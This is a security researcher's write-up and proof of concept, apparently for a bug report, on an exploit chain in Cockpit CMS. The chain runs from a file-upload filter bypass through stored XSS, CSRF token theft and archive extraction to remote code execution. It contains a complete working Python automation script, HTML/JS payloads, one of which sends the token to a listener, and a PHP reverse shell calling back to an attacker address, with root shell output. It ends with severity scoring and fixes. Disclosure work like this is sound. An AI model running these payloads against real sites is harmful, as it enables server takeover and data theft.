# Cockpit CMS: Stored XSS via File Upload to RCE

> Chain: incomplete extension denylist + MIME sniffing bypass → stored XSS → CSRF-protected unzip endpoint abused → arbitrary PHP written to web root → remote code execution.

## Vuln 1: Stored XSS via File Upload → RCE

The assets upload endpoint checks a file extension denylist and sniffs the MIME type, but the
denylist misses `.shtml` and the MIME check can be fooled by prepending a `GIF89a` magic-byte
header to an HTML payload. The result: an HTML/JS file gets stored and later served back by the
browser as executable HTML.

Upload request: note the `GIF89a` prefix tricking the MIME sniffer, and the `.shtml` extension
that isn't on the denylist:

```
POST /assets/upload HTTP/1.1
Host: localhost:8080
Content-Type: multipart/form-data; boundary=----...
...
------...
Content-Disposition: form-data; name="file"; filename="test.shtml"
Content-Type: application/x-php

GIF89a
<html>
<body>
<script>alert("XSS")</script>
</body>
</html>
------...--
```

![Burp request uploading the .shtml payload](../evidence/image.png)

The server accepts it and returns the stored path:

![Burp response showing the stored asset path](../evidence/image2.png)

Visiting the stored file confirms the script executes in-browser on the app's own origin:

`http://localhost:8080/storage/uploads/2026/10/28/test_uid_6ae2341b02d15.shtml`

![Alert box firing from the stored .shtml file](../evidence/image3.png)

**Why this works:** the vulnerable logic in Cockpit's assets controller builds a denylist that's
missing `shtml`, and sniffs MIME from file content rather than validating it against the claimed
extension:

```php
$forbiddenExtension = ['bat', 'exe', 'cab', 'php', 'phar', 'phtml', 'htaccess'];
$forbiddenMime = [
    'application/x-php', 'application/x-sh', 'text/html', 'application/xhtml+xml',
];

if (isset($files['name']) && is_array($files['name'])) {
    // ... MIME is detected via finfo on file content, so a GIF89a prefix
    // makes a stored HTML file register as image/gif.
}
```

![Source showing the forbidden extension/MIME arrays](../evidence/image4.png)

## Severity (first pass): Medium, not Critical, and why

Two things cut the raw impact of the XSS alone:

1. **Auth + permission required to upload.** This isn't an unauthenticated bug: it needs a
   specific role with upload rights, which pushes it toward "self-XSS-adjacent, but stored and
   shareable" rather than zero-auth critical.
2. **`HttpOnly` on session cookies.** Kills silent cookie theft via `document.cookie`, so the
   attack has to pivot to something else.

Stored XSS with `HttpOnly` cookies is still dangerous, though, because the attacker's script runs
*inside* the authenticated session of whoever views the link:

- `fetch()`/`XMLHttpRequest` from the XSS context still carries the session cookie automatically,
  so admin APIs are reachable if there's no separate (or DOM-readable) CSRF token.
- Anything non-`HttpOnly` (`localStorage`, `sessionStorage`, CSRF tokens embedded in the page)
  is readable.
- In-app phishing/pivoting (fake login forms, redirects) is possible.
- **The big one:** if a higher-privileged user ever views the uploaded asset (asset manager,
  moderation queue, "recent uploads" widget), this flips from "attacker XSS's themselves" to
  "upload-permission user compromises an admin." That's the horizontal → vertical escalation path
  that actually matters for scoring.

Suggested CVSS 3.1 for the XSS alone: `AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N` → ~5.4 (Medium),
bumped toward High (~7.x) once same-site privilege escalation to an admin viewer is demonstrated.

## Escalating: stealing the CSRF token

Cockpit exposes its CSRF token as a `data-csrf` attribute on `<html>`, readable from the DOM by
any script running on the origin, including our stored XSS. First PoC just exfiltrates it to a
listener to confirm it's reachable:

```html
<!DOCTYPE html>
<html>
<body>
<script>
  fetch("http://localhost:8080")
    .then(r => r.text())
    .then(body => {
      const doc = new DOMParser().parseFromString(body, "text/html");
      const csrf = doc.documentElement.getAttribute("data-csrf");
      return fetch("http://localhost:9001/test?data-csrf=" + encodeURIComponent(csrf ?? ""),
                   { mode: "no-cors" });
    });
</script>
</body>
</html>
```

## Weaponizing the token: CSRF into `/finder/api` unzip

With a valid CSRF token in hand, the next step is calling the file manager's `unzip` action on a
zip we control, so its contents land on disk. First attempt (submitted manually, no token):

```html
<form action="http://localhost:8080/finder/api" method="GET">
  <input type="hidden" name="cmd" value="unzip">
  <input type="hidden" name="path" value="/">
  <input type="hidden" name="zip" value="storage/uploads/2026/10/28/probe_uid_6ae1e8f55967b.zip">
  <input type="hidden" name="root" value="">
  <button type="submit">Submit test request</button>
</form>
```

This failed: the endpoint is CSRF-protected. Final working version fetches a fresh token first,
then submits the form with it attached:

```html
<!DOCTYPE html>
<html>
<body>
  <h2>CSRF PoC - Unzip endpoint</h2>
  <form id="csrfForm" action="http://localhost:8080/finder/api" method="GET">
    <input type="hidden" name="cmd" value="unzip">
    <input type="hidden" name="path" value="/">
    <input type="hidden" name="zip" value="storage/uploads/2026/10/28/test_uid_6ae24331a92f8.zip">
    <input type="hidden" name="root" value="#root:">
    <input type="hidden" name="xcsrftoken" id="xcsrftoken" value="">
    <button type="submit" disabled>Submit test request</button>
  </form>
  <script>
    const form = document.getElementById("csrfForm");
    const button = form.querySelector("button");
    fetch("http://localhost:8080")
      .then(r => r.text())
      .then(body => {
        const doc = new DOMParser().parseFromString(body, "text/html");
        const csrf = doc.documentElement.getAttribute("data-csrf");
        if (!csrf) throw new Error("data-csrf not found");
        document.getElementById("xcsrftoken").value = csrf;
        button.disabled = false;
      });
  </script>
</body>
</html>
```

![Page rendering the CSRF PoC form, token fetched automatically](../evidence/image5.png)

Firing the form confirms the unzip call succeeds and the zip's contents (including our planted
`shell.php`) are extracted straight into web root. The same extension/MIME checks applied to
direct uploads are never re-applied to files pulled out of an archive:

```
GET /finder/api?cmd=unzip&path=%2F&zip=storage%2Fuploads%2F2026%2F10%2F28%2Ftest_uid_6ae24c6ca2d2.zip&root=%23root%3A&xcsrftoken=...
...
HTTP/1.1 200 OK
{"success":true}
```

![Burp request/response for the successful unzip call](../evidence/image6.png)

## Getting a shell

With `shell.php` now sitting in web root, hitting it triggers the reverse shell:

`http://localhost:8080/shell.php`

![Browser navigating to shell.php](../evidence/image7.png)

```
┌──(kali@kali)-[~/Desktop/CVE-Hunt/Cockpit]
└─$ rlwrap nc -nlvp 4444
listening on [any] 4444 ...
connect to [192.168.1.9] from (UNKNOWN) [172.17.0.2] 44578
/bin/sh: 0: can't access tty; job control turned off
# id
uid=0(root) gid=0(root) groups=0(root)
```

![Netcat catching the reverse shell as root](../evidence/image8.png)

A directory listing on the box confirms the planted files landed in `storage/uploads`:

![Terminal showing the uploaded shell.php and zip on disk](../evidence/image9.png)

## Proving the privilege-escalation path (low-priv uploader → admin RCE)

To confirm the real-world impact, not just "attacker XSS's themselves", the chain was replayed
end-to-end as a low-privileged account, with an admin viewing the resulting link.

First, a low-privilege role with only the `Upload assets` permission:

![Creating the MEMBER role with upload-only permissions](../evidence/image10.png)

Then a user assigned to that role:

![Creating the low-privilege "user" account](../evidence/image11.png)

```
user:Passw0rd!
```

Logged in as that low-privilege user, the automation script below runs the full chain (login →
build `shell.php`+zip → upload zip → upload the self-triggering CSRF/XSS page → wait for an admin
to open the link):

```
┌──(kali@kali)-[~/Desktop/CVE-Hunt/Cockpit]
└─$ python3 xss_poc.py localhost 8080 user Passw0rd!
[+] By Default netcat listener will be listening on port 4444 on 192.168.1.9
[+] Login status: 200
[+] Created shell.php and test.zip
[+] Zip Upload Status: 200
[+] XSS Upload status: 200
[+] CSRF malicious file uploaded successfully
[+] Link =  http://localhost:8080/storage/uploads/2026/10/28/test_uid_6ae272bbaf8e8.shtml
[+] Waiting for administrator to execute the file
```

As admin, simply opening the uploaded link is enough: the page auto-fetches a fresh admin CSRF
token and submits the unzip request on the admin's behalf:

`http://localhost:8080/storage/uploads/2026/10/28/test_uid_6ae272bbaf8e8.shtml`

The listener catches a root shell again, this time triggered purely by the admin's browser:

```
└─$ rlwrap nc -nlvp 4444
listening on [any] 4444 ...
connect to [192.168.1.9] from (UNKNOWN) [172.17.0.2] 59048
# id
uid=0(root) gid=0(root) groups=0(root)
```

<!-- confirms: low-priv uploader + one admin page view = full RCE as root -->

### Automation script (`xss_poc.py`)

```python
import re
import sys
import requests
import json
import time
import zipfile

if len(sys.argv) != 5:
    print("[+] Usage: python3 xss_poc.py <target> <port> <username> <password>")
    sys.exit(1)

print("[+] By Default netcat listener will be listening on port 4444 on 192.168.1.9")
target = sys.argv[1]
port = sys.argv[2]
USER = sys.argv[3]
PASSWORD = sys.argv[4]
BASE_URL = "http://%s:%s" % (target, port)
session = requests.Session()

# Headers shared by every request in the session
session.headers.update({
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.5",
    "X-Requested-With": "XMLHttpRequest",
    "Origin": BASE_URL,
})

def find(pattern, text, what):
    """Return the first regex group or exit with a clear error."""
    m = re.search(pattern, text)
    if not m:
        sys.exit(f"Could not find {what} in the page (pattern: {pattern})")
    return m.group(1)

def get_login_tokens():
    r = session.get(f"{BASE_URL}/auth/login")
    r.raise_for_status()
    header_csrf = find(r'data-csrf=["\']([^"\']+)["\']', r.text, "header CSRF token")
    login_csrf = find(r'csrf:\s*["\']([^"\']+)["\']', r.text, "login CSRF token")
    return header_csrf, login_csrf

def login():
    header_csrf, login_csrf = get_login_tokens()
    r = session.post(
        f"{BASE_URL}/auth/check",
        json={"auth": {"user": USER, "password": PASSWORD}, "csrf": login_csrf},
        headers={"X-CSRF-TOKEN": header_csrf, "Referer": f"{BASE_URL}/auth/login"},
    )
    print("[+] Login status:", r.status_code)
    r.raise_for_status()

def get_fresh_csrf():
    login()
    # Session is renewed on login, so the pre-login token is stale;
    # load an authenticated page and read the new token from it.
    r = session.get(f"{BASE_URL}/assets")
    r.raise_for_status()
    if "/auth/login" in r.url:
        sys.exit("Login did not work: redirected back to the login page.")
    return find(r'data-csrf=["\']([^"\']+)["\']', r.text, "post-login CSRF token")

def create_php_zip():
    php_payload = """<?php $s=fsockopen("192.168.1.9",4444);
$p=proc_open("/bin/sh -i",array(0=>$s,1=>$s,2=>$s),$pipes); ?>"""
    with open("shell.php", "w") as f:
        f.write(php_payload)
    with zipfile.ZipFile("test.zip", "w", zipfile.ZIP_DEFLATED) as z:
        z.write("shell.php")
    print("[+] Created shell.php and test.zip")

def upload_zip(csrf):
    create_php_zip()
    url = f"{BASE_URL}/assets/upload"
    headers = {"X-CSRF-TOKEN": csrf}
    data = {"folder": "", "relativePath": "null", "name": "test.zip", "type": "application/zip"}
    with open("test.zip", "rb") as f:
        files = {"file": ("testzip.zip", f, "application/zip")}
        response = session.post(url, headers=headers, data=data, files=files, timeout=10)
    if response.ok:
        result = response.json()
        if result.get("assets"):
            print("[+] Zip Upload Status:", response.status_code)
            path = result["assets"][0]["path"].lstrip("/")
            return path

def upload_XSS(csrf):
    path_to_zip = upload_zip(csrf)
    url = f"{BASE_URL}/assets/upload"
    headers = {"X-CSRF-TOKEN": csrf}
    # Self-triggering page: fetches a fresh (admin's) CSRF token on load,
    # then auto-submits the unzip request using it.
    content = """GIF89a
<!DOCTYPE html>
<html>
<body>
  <h2>CSRF PoC - Unzip endpoint</h2>
  <form id="csrfForm" action="http://%s:%s/finder/api" method="GET">
    <input type="hidden" name="cmd" value="unzip">
    <input type="hidden" name="path" value="/">
    <input type="hidden" name="zip" value="storage/uploads/%s">
    <input type="hidden" name="root" value="#root:">
    <input type="hidden" name="xcsrftoken" id="xcsrftoken" value="">
    <button type="submit" disabled>Submit test request</button>
  </form>
  <script>
    const form = document.getElementById("csrfForm");
    const button = form.querySelector("button");
    fetch("http://%s:%s")
      .then(response => response.text())
      .then(body => {
        const doc = new DOMParser().parseFromString(body, "text/html");
        const csrf = doc.documentElement.getAttribute("data-csrf");
        if (!csrf) throw new Error("data-csrf not found");
        document.getElementById("xcsrftoken").value = csrf;
        button.disabled = false;
      })
      .catch(error => console.error(error));
  </script>
</body>
</html>
""" % (target, port, path_to_zip, target, port)
    files = {"file": ("testhtml.shtml", content, "application/x-php")}
    data = {"folder": "", "relativePath": "null", "name": "shell.php", "type": "application/x-php"}
    response = session.post(url, headers=headers, data=data, files=files, timeout=15)
    print("[+] XSS Upload status:", response.status_code)
    return response

def Trigger_shell():
    url = f"{BASE_URL}/shell.php"
    print("[+] Waiting for administrator to execute the file")
    while True:
        try:
            response = session.get(url, timeout=5)
            if response.status_code == 200:
                print("[+] Check your netcat listener on port 4444")
                return
        except requests.RequestException:
            pass
        time.sleep(5)

csrf = get_fresh_csrf()
response = upload_XSS(csrf)
if response.ok:
    result = response.json()
    if result.get("assets"):
        path = result["assets"][0]["path"].lstrip("/")
        link = f"{BASE_URL}/storage/uploads/{path}"
        print("[+] CSRF malicious file uploaded successfully \n[+] Link = ", link)
        Trigger_shell()
```

## Consolidated vulnerability list

### Individual vulnerabilities

**Vuln #1: Incomplete extension denylist** (`CWE-184`)
`$forbiddenExtension` blocks `htm`, `html`, `xhtml` but omits `shtml`. Root cause enabling the
whole chain.
- Severity: Low-Medium standalone, not exploitable alone, just a filter gap.
- Not independently scored; it's a contributing factor, not a reachable vuln on its own.

**Vuln #2: Content-type/magic-byte sniffing bypass** (`CWE-434`)
`finfo`-based MIME sniffing is defeated by prepending `GIF89a`, so a `.shtml` file is
misclassified as `image/gif` and bypasses `$forbiddenMime`.
- Severity: Medium standalone, `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N` -> ~4.3
- Alone, this just gets an attacker-controlled file stored; impact depends entirely on what
  happens to it next (Vuln #3).

**Vuln #3: Stored XSS via extension-based Content-Type on upload serving** (`CWE-79`)
Enabled by #1 and #2: the `.shtml` file is served back with a browser-interpreted content type,
executing attacker JS in the viewer's session on the app's own origin.
- Severity: High standalone, `AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N` -> ~7.4
- Scope change (`S:C`) because a low-priv uploader's payload executes in a superadmin's session,
  already a privilege boundary cross before the unzip step.

**Vuln #4: Inconsistent validation on archive extraction** (`CWE-20`)
The same `$forbiddenExtension`/`$forbiddenMime` checks applied to direct uploads are never
re-applied to files inside an extracted `.zip`. Confirmed by the PoC: `shell.php` rides inside
`test.zip` (an allowed type), uploads cleanly, and lands at web root fully intact on extraction.
- Severity: High standalone if the unzip endpoint were directly reachable.
- As actually deployed (superadmin-only, CSRF-protected): not independently reachable by a
  low-priv attacker; severity is only realized through the chain.

**Not a standalone finding, a mechanism, not a bug:** CSRF-token exfiltration via the DOM-readable
`data-csrf` attribute, and the resulting CSRF bypass on `/finder/api`. The token is intentionally
DOM-readable for the app's own JS; the control is defeated as an expected consequence of Vuln #3,
not because the CSRF check itself is broken. Document it as part of #3's exploitation, not as its
own `CWE-352` entry.

### The chain (headline finding)

`#1 + #2 → #3 → (CSRF defeat) → #4 → RCE`

| | |
|---|---|
| **Vector** | `AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:H` |
| **Score** | **9.0, Critical** |
| **Preconditions** | Authenticated, upload-only (lowest-priv) account; superadmin views the uploaded file once |
| **Impact** | Full remote code execution as the service account running the unzip job (web root write → direct PHP execution) |

## What to test/report next to firm up the rating

1. Does an admin or higher-privileged role ever view uploaded assets (asset manager, moderation
   queue, "recent media" widget)? If yes, report it explicitly: it moves Medium to High/Critical
   (horizontal → vertical privilege escalation).
2. Is there a CSRF token, and is it readable via JS from the DOM (`<meta>` tag, hidden input,
   cookie without `HttpOnly`)? If readable, authenticated requests can be forged as the victim.
3. Check `SameSite` on the session cookie: `Lax`/`None` affects how exploitable a cross-site
   delivered link is.

## Suggested report structure

1. **Lead with the chain** as the Critical/9.0 headline finding, this is what gets
   paid/prioritized.
2. **List #1, #2, #3, #4 as individually-numbered findings underneath**, each with its own CWE and
   fix recommendation, cross-referenced to the chain (e.g. *"This finding is also Step 2 of the
   critical chain described above"*). Lets triage teams patch any single link while still crediting
   each root cause.
3. **Fix recommendations per root cause, not just per symptom:**
   - `#1` → add `shtml`, `shtm`, `stm` (and any other SSI variants) to the denylist, or switch to
     an allowlist model.
   - `#2` → don't rely on sniffed MIME alone; validate magic bytes *match* the claimed/extension
     type, don't just check against a blocklist.
   - `#3` → serve all user uploads with `Content-Disposition: attachment` and/or from a
     cookie-isolated subdomain, and set `X-Content-Type-Options: nosniff`.
   - `#4` → re-run upload validation against every entry during extraction, or extract archives
     into a non-executable, non-web-accessible directory.

That gives a defensible, well-scoped submission: four root causes, one critical chain, nothing
over- or under-claimed.
